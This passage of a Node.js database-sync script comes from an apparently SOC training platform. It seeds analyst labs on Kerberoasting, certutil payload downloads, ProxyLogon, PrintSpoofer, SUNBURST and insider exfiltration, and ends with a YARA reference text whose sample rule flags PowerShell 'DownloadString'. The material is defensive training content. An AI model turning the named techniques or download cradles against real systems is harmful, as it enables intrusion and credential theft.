  for (const [id, category, title, mitre, isTruePositive] of updates) {
    stmt.run(category, title, mitre, isTruePositive, id);
  }
  // Deliberately does NOT reopen closed alerts. Re-running this script on a
  // live cohort used to flip every closed alert back to 'open', undoing triage
  // state that sync-lab-content.js goes out of its way to preserve.
  console.log(`  ✓ Normalized ${updates.length} alert labels and triage baselines`);
}

// Leaderboard — ensure rows exist for all analysts (INSERT OR IGNORE = safe)
db.prepare(`INSERT OR IGNORE INTO leaderboard (user_id, total_score, rank, labs_completed, accuracy)
  SELECT id, 0, 0, 0, 0.0 FROM users WHERE role = 'analyst' AND is_active = 1`).run();

// Pin graduation capstone to end of lab list
db.prepare(`UPDATE labs SET order_index = 999 WHERE slug = 'graduation-capstone'`).run();

// Correct title for graduation capstone
db.prepare(`UPDATE labs SET title = 'Graduation Capstone — Operation Nightfall' WHERE slug = 'graduation-capstone'`).run();

// Rename regular malware lab to avoid confusion
db.prepare(`UPDATE labs SET title = 'FinCorp Breach — Multi-Stage Incident Investigation' WHERE slug = 'malware-analysis'`).run();

// Add reference column if missing, then populate for knowledge-only labs
try { db.prepare(`ALTER TABLE labs ADD COLUMN reference TEXT`).run(); } catch {}
db.prepare(`UPDATE labs SET reference = ? WHERE slug = 'soc-metrics'`).run(
  'MTTD (Mean Time to Detect): Time from when the attack starts to when the SOC first detects it.\n\nMTTA (Mean Time to Acknowledge): Time from alert firing to an analyst acknowledging it.\n\nMTTR (Mean Time to Respond): Time from detection to full containment.\n\nDwell Time = MTTD in most contexts.\n\nFalse Positive Rate = (False Positives / Total Alerts) x 100\n\nExample: Attack 01:00, Detected 05:00, Contained 09:00\n  MTTD = 4h  |  MTTR = 8h  |  Time to contain after detection = 4h\n\nAlert Fatigue: Too many alerts (especially false positives) cause analysts to miss real threats.'
);
db.prepare(`UPDATE labs SET reference = ? WHERE slug = 'ir-frameworks'`).run(
  'NIST SP 800-61 IR Lifecycle (6 Phases):\n1. Preparation\n2. Detection & Analysis — triage here\n3. Containment (short + long term)\n4. Eradication\n5. Recovery\n6. Post-Incident Activity (lessons learned)\n\nCyber Kill Chain (7 Stages):\nReconnaissance > Weaponisation > Delivery > Exploitation > Installation > C2 > Actions on Objectives\n\nDiamond Model (4 nodes):\nAdversary <-> Capability <-> Infrastructure <-> Victim\nMaps relationships between who attacked, how, from where, and who was targeted.'
);

const newSocLabs = [
  {slug:'soc-kerberoasting',title:'Kerberoasting Detection \u2014 Analysing TGS Ticket Volume Anomaly',lab_id:'ADV-SOC-01',session_tag:'Advanced Track \u00b7 Credential Attacks',description:'Analyse a domain controller alert showing 847 Kerberos TGS ticket requests in 90 seconds.',difficulty:'intermediate',category:'Credential Security',points:120,alert_refs:'["ALT-221"]',order_index:123,is_visible:1},
  {slug:'soc-lolbin-certutil',title:'LOLBin Abuse \u2014 certutil.exe Payload Download Detection',lab_id:'ADV-SOC-02',session_tag:'Advanced Track \u00b7 Defense Evasion',description:'Sysmon captured certutil.exe downloading a Cobalt Strike stager from an external IP.',difficulty:'intermediate',category:'Defense Evasion',points:120,alert_refs:'["ALT-222"]',order_index:124,is_visible:1},
  {slug:'soc-fp-nessus-scan',title:'Authorised Scanner Triage \u2014 Nessus Vulnerability Scan',lab_id:'ADV-SOC-03',session_tag:'Advanced Track \u00b7 Alert Triage',description:'Suricata fired a port scan detection. Determine if this is an attack or authorised scanning.',difficulty:'beginner',category:'SOC Operations',points:100,alert_refs:'["ALT-223"]',order_index:125,is_visible:1},
  {slug:'soc-active-ransomware',title:'Active Ransomware Response \u2014 Mass File Encryption in Progress',lab_id:'ADV-SOC-04',session_tag:'Advanced Track \u00b7 Incident Response',description:'14,000 files are being encrypted right now. Analyse and contain the active ransomware.',difficulty:'advanced',category:'Incident Response',points:150,alert_refs:'["ALT-224"]',order_index:126,is_visible:1},
  {slug:'soc-proxylogon',title:'CVE-2021-26855 ProxyLogon \u2014 Exchange Server Exploitation',lab_id:'ADV-SOC-05',session_tag:'Advanced Track \u00b7 CVE Exploitation',description:'IIS logs show ProxyLogon exploitation. Determine if exploitation succeeded.',difficulty:'advanced',category:'CVE Exploitation',points:140,alert_refs:'["ALT-225"]',order_index:127,is_visible:1},
  {slug:'soc-fp-cicd-bruteforce',title:'CI/CD Account Triage \u2014 Service Account After Password Rotation',lab_id:'ADV-SOC-06',session_tag:'Advanced Track \u00b7 Alert Triage',description:'140 failed logons for a service account. Real brute force or configuration error?',difficulty:'intermediate',category:'SOC Operations',points:110,alert_refs:'["ALT-226"]',order_index:128,is_visible:1},
  {slug:'soc-printspoofer',title:'PrintSpoofer Privilege Escalation \u2014 IIS AppPool to SYSTEM',lab_id:'ADV-SOC-07',session_tag:'Advanced Track \u00b7 Privilege Escalation',description:'PrintSpoofer escalated IIS AppPool to SYSTEM and dumped lsass credentials.',difficulty:'advanced',category:'Privilege Escalation',points:140,alert_refs:'["ALT-227"]',order_index:129,is_visible:1},
  {slug:'soc-insider-exfil',title:'Insider Threat \u2014 Mass SharePoint Exfiltration After Resignation',lab_id:'ADV-SOC-08',session_tag:'Advanced Track \u00b7 Insider Threat',description:'4.2 GB downloaded from SharePoint on the day an employee resigned.',difficulty:'intermediate',category:'Exfiltration',points:130,alert_refs:'["ALT-228"]',order_index:130,is_visible:1},
  {slug:'soc-sunburst',title:'Supply Chain Attack \u2014 SUNBURST SolarWinds Backdoor',lab_id:'ADV-SOC-09',session_tag:'Advanced Track \u00b7 Supply Chain',description:'SolarWinds Orion beaconing to a nation-state C2 domain since 2020.',difficulty:'advanced',category:'Supply Chain',points:150,alert_refs:'["ALT-229"]',order_index:131,is_visible:1},
  {slug:'soc-fp-devops-ssh',title:'Authorised Cloud SSH Triage \u2014 DevOps to AWS EC2',lab_id:'ADV-SOC-10',session_tag:'Advanced Track \u00b7 Alert Triage',description:'Firewall SSH alert for a DevOps engineer connecting to a cloud server.',difficulty:'beginner',category:'SOC Operations',points:100,alert_refs:'["ALT-230"]',order_index:132,is_visible:1},
];
const insertLab = db.prepare(`INSERT OR IGNORE INTO labs (slug,title,lab_id,session_tag,description,difficulty,category,points,alert_refs,order_index,is_visible) VALUES (?,?,?,?,?,?,?,?,?,?,?)`);
for (const l of newSocLabs) {
  insertLab.run(l.slug,l.title,l.lab_id,l.session_tag,l.description,l.difficulty,l.category,l.points,l.alert_refs,l.order_index,l.is_visible);
}
console.log(`  ✓ Synced ${newSocLabs.length} new SOC labs`);

// Sync questions for new SOC labs
const newSocQuestions = require('./database/new-soc-questions.js');
const updateQ = db.prepare(`UPDATE questions SET
  question=?, answer_type=?, options=?, correct_answer=?, points=?, hint=?, explanation=?, difficulty=?
  WHERE lab_id=? AND order_index=?`);
const insertQ = db.prepare(`INSERT INTO questions
  (lab_id,order_index,question,answer_type,options,correct_answer,points,hint,explanation,difficulty)
  VALUES (?,?,?,?,?,?,?,?,?,?)`);
let qSynced = 0;
for (const q of newSocQuestions) {
  const lab = db.prepare(`SELECT id FROM labs WHERE slug=?`).get(q.lab_slug);
  if (!lab) continue;
  const updated = updateQ.run(
    q.question, q.answer_type, q.options || null, q.correct_answer,
    q.points, q.hint, q.explanation, q.difficulty,
    lab.id, q.order_index
  );
  if (updated.changes === 0) {
    insertQ.run(lab.id, q.order_index, q.question, q.answer_type, q.options || null, q.correct_answer, q.points, q.hint, q.explanation, q.difficulty);
  }
  qSynced++;
}
console.log(`  ✓ Synced ${qSynced} questions for new SOC labs`);

const lab = db.prepare(`SELECT slug, title, order_index FROM labs WHERE slug = 'graduation-capstone'`).get();

db.prepare(`UPDATE labs SET reference = ? WHERE slug = 'yara-rules'`).run(
  'YARA = Yet Another Recursive Acronym. Created by Victor Alvarez at VirusTotal.\n\nBasic rule structure:\nrule RuleName {\n  strings:\n    $a = "powershell" nocase\n    $b = "DownloadString" nocase\n  condition:\n    all of them\n}\n\nKey string modifiers:\n  nocase    — case-insensitive match (POWERSHELL = powershell)\n  wide      — matches Unicode/UTF-16 strings\n  fullword  — only matches complete words\n\nKey conditions:\n  all of them     — every string must match\n  any of them     — at least 1 string must match\n  2 of them       — at least 2 strings must match\n  #a > 5          — string $a appears more than 5 times\n\nYARA integrates with: Wazuh, ClamAV, VirusTotal, CrowdStrike, SentinelOne, MISP'
);

console.log('  ✓ Leaderboard entries verified (existing scores preserved)');
console.log('  ✓ Graduation capstone pinned last:', lab ? lab.order_index : 'not found');
db.close();
